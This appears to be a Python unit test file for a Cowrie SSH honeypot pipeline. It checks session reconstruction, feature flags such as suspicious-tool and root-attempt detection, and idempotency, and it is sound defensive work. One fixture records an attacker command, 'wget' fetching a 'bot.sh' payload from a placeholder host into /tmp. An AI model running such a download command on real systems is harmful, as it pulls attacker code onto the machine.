"""Unit tests for deterministic session reconstruction and feature derivation."""

import json
from pathlib import Path
import tempfile
import unittest

from database import get_connection, init_db
from src.ingestion import ingest_cowrie_logs
from src.session_builder import reconstruct_sessions


class TestSessionReconstruction(unittest.TestCase):
    """Test suite verifying session reconstruction, feature extraction, and idempotency."""

    def setUp(self) -> None:
        """Create temporary test environment with isolated DB and log files."""
        self.temp_dir = tempfile.TemporaryDirectory()
        self.base_dir = Path(self.temp_dir.name)
        self.db_path = self.base_dir / "test_honeypot.db"
        self.log_path = self.base_dir / "cowrie.json"
        self.hmac_key_path = self.base_dir / ".hmac_key"
        init_db(self.db_path)

    def tearDown(self) -> None:
        """Clean up temporary test environment."""
        self.temp_dir.cleanup()

    def test_reconstruct_full_lifecycle(self) -> None:
        """Verify full lifecycle session aggregation with all specification features."""
        events = [
            # Connect event
            {
                "eventid": "cowrie.session.connect",
                "session": "sess-full-01",
                "src_ip": "203.0.113.10",
                "src_port": 49152,
                "system": "sensor-west",
                "protocol": "ssh",
                "timestamp": "2026-11-08T12:00:00.000000Z",
            },
            # 1 failed login with root attempt
            {
                "eventid": "cowrie.login.failed",
                "session": "sess-full-01",
                "username": "root",
                "password": "dummy_pass_1",
                "timestamp": "2026-11-08T12:00:05.000000Z",
            },
            # 1 successful login with non-root user
            {
                "eventid": "cowrie.login.success",
                "session": "sess-full-01",
                "username": "admin",
                "password": "dummy_pass_2",
                "timestamp": "2026-11-08T12:00:10.000000Z",
            },
            # Command with suspicious tool (wget)
            {
                "eventid": "cowrie.command.input",
                "session": "sess-full-01",
                "input": "wget http://192.0.2.1/bot.sh -O /tmp/bot.sh",
                "timestamp": "2026-11-08T12:00:15.000000Z",
            },
            # Command with reconnaissance tool (whoami)
            {
                "eventid": "cowrie.command.input",
                "session": "sess-full-01",
                "input": "whoami",
                "timestamp": "2026-11-08T12:00:20.000000Z",
            },
            # File download event
            {
                "eventid": "cowrie.session.file_download",
                "session": "sess-full-01",
                "url": "http://192.0.2.1/bot.sh",
                "outfile": "bot.sh",
                "timestamp": "2026-11-08T12:00:22.000000Z",
            },
            # Closed event with explicit duration
            {
                "eventid": "cowrie.session.closed",
                "session": "sess-full-01",
                "duration": 25.5,
                "timestamp": "2026-11-08T12:00:25.500000Z",
            },
        ]

        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)
        count = reconstruct_sessions(self.db_path)
        self.assertEqual(count, 1)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM sessions WHERE session_id = 'sess-full-01';")
            row = cursor.fetchone()
            self.assertIsNotNone(row)

            # Lifecycle verification
            self.assertEqual(row["session_id"], "sess-full-01")
            self.assertEqual(row["sensor"], "sensor-west")
            self.assertEqual(row["source_ip"], "203.0.113.10")
            self.assertEqual(row["source_port"], 49152)
            self.assertEqual(row["protocol"], "ssh")
            self.assertEqual(row["status"], "closed")
            self.assertEqual(row["start_time"], "2026-11-08T12:00:00.000000Z")
            self.assertEqual(row["end_time"], "2026-11-08T12:00:25.500000Z")
            self.assertAlmostEqual(row["duration_sec"], 25.5)

            # Feature counters verification
            self.assertEqual(row["login_attempts"], 2)
            self.assertEqual(row["login_successes"], 1)
            self.assertEqual(row["commands_count"], 2)
            self.assertEqual(row["downloads_count"], 1)
            self.assertEqual(row["has_suspicious_tool"], 1)
            self.assertEqual(row["has_root_attempt"], 1)
            self.assertEqual(row["has_recon_command"], 1)
        finally:
            conn.close()

    def test_incomplete_session_fallback(self) -> None:
        """Verify incomplete session without closed event retains 'active' status and computes duration delta."""
        events = [
            {
                "eventid": "cowrie.session.connect",
                "session": "sess-active-02",
                "timestamp": "2026-11-08T14:00:00Z",
            },
            {
                "eventid": "cowrie.command.input",
                "session": "sess-active-02",
                "input": "ls -la",
                "timestamp": "2026-11-08T14:00:30Z",
            },
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)
        reconstruct_sessions(self.db_path)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM sessions WHERE session_id = 'sess-active-02';")
            row = cursor.fetchone()
            self.assertIsNotNone(row)
            self.assertEqual(row["status"], "active")
            self.assertEqual(row["start_time"], "2026-11-08T14:00:00Z")
            self.assertEqual(row["end_time"], "2026-11-08T14:00:30Z")
            self.assertAlmostEqual(row["duration_sec"], 30.0)
        finally:
            conn.close()

    def test_downloads_count_strictly_excludes_uploads(self) -> None:
        """Verify cowrie.session.file_upload events are not counted as downloads."""
        events = [
            {
                "eventid": "cowrie.session.connect",
                "session": "sess-upload-test",
                "timestamp": "2026-11-08T15:00:00Z",
            },
            {
                "eventid": "cowrie.session.file_upload",
                "session": "sess-upload-test",
                "timestamp": "2026-11-08T15:00:05Z",
            },
            {
                "eventid": "cowrie.session.file_download",
                "session": "sess-upload-test",
                "timestamp": "2026-11-08T15:00:10Z",
            },
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)
        reconstruct_sessions(self.db_path)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT downloads_count FROM sessions WHERE session_id = 'sess-upload-test';")
            row = cursor.fetchone()
            # Only 1 download, upload event strictly excluded
            self.assertEqual(row["downloads_count"], 1)
        finally:
            conn.close()

    def test_boolean_features_detection_and_negative_cases(self) -> None:
        """Verify positive and negative detection for boolean features without guessing."""
        # Session A: benign command, non-root login
        events_a = [
            {"eventid": "cowrie.session.connect", "session": "s-clean", "timestamp": "2026-11-08T16:00:00Z"},
            {"eventid": "cowrie.login.failed", "session": "s-clean", "username": "guest", "timestamp": "2026-11-08T16:00:01Z"},
            {"eventid": "cowrie.command.input", "session": "s-clean", "input": "echo hello", "timestamp": "2026-11-08T16:00:02Z"},
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events_a:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)
        reconstruct_sessions(self.db_path)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM sessions WHERE session_id = 's-clean';")
            row = cursor.fetchone()
            self.assertEqual(row["has_suspicious_tool"], 0)
            self.assertEqual(row["has_root_attempt"], 0)
            self.assertEqual(row["has_recon_command"], 0)
        finally:
            conn.close()

    def test_ignore_unknown_session_events(self) -> None:
        """Verify events with session_id = 'unknown' are skipped during session reconstruction."""
        events = [
            {"eventid": "cowrie.direct-tcpip.data", "session": "unknown", "timestamp": "2026-11-08T17:00:00Z"},
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)
        count = reconstruct_sessions(self.db_path)
        self.assertEqual(count, 0)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT COUNT(*) AS cnt FROM sessions;")
            self.assertEqual(cursor.fetchone()["cnt"], 0)
        finally:
            conn.close()

    def test_reconstruction_idempotency(self) -> None:
        """Verify repeated session reconstruction runs yield identical values with zero double-counting."""
        events = [
            {"eventid": "cowrie.session.connect", "session": "sess-idem", "timestamp": "2026-11-08T18:00:00Z"},
            {"eventid": "cowrie.login.failed", "session": "sess-idem", "username": "root", "timestamp": "2026-11-08T18:00:05Z"},
            {"eventid": "cowrie.command.input", "session": "sess-idem", "input": "id", "timestamp": "2026-11-08T18:00:10Z"},
        ]
        with open(self.log_path, "w", encoding="utf-8") as f:
            for ev in events:
                f.write(json.dumps(ev) + "\n")

        ingest_cowrie_logs(self.log_path, self.db_path, self.hmac_key_path)

        # Run 3 consecutive reconstruction passes
        reconstruct_sessions(self.db_path)
        reconstruct_sessions(self.db_path)
        reconstruct_sessions(self.db_path)

        conn = get_connection(self.db_path)
        try:
            cursor = conn.cursor()
            cursor.execute("SELECT * FROM sessions WHERE session_id = 'sess-idem';")
            row = cursor.fetchone()
            # Counters must reflect exact counts, no double or triple counting
            self.assertEqual(row["login_attempts"], 1)
            self.assertEqual(row["commands_count"], 1)
            self.assertEqual(row["has_root_attempt"], 1)
            self.assertEqual(row["has_recon_command"], 1)

            cursor.execute("SELECT COUNT(*) AS cnt FROM sessions;")
            self.assertEqual(cursor.fetchone()["cnt"], 1)
        finally:
            conn.close()


if __name__ == "__main__":
    unittest.main()

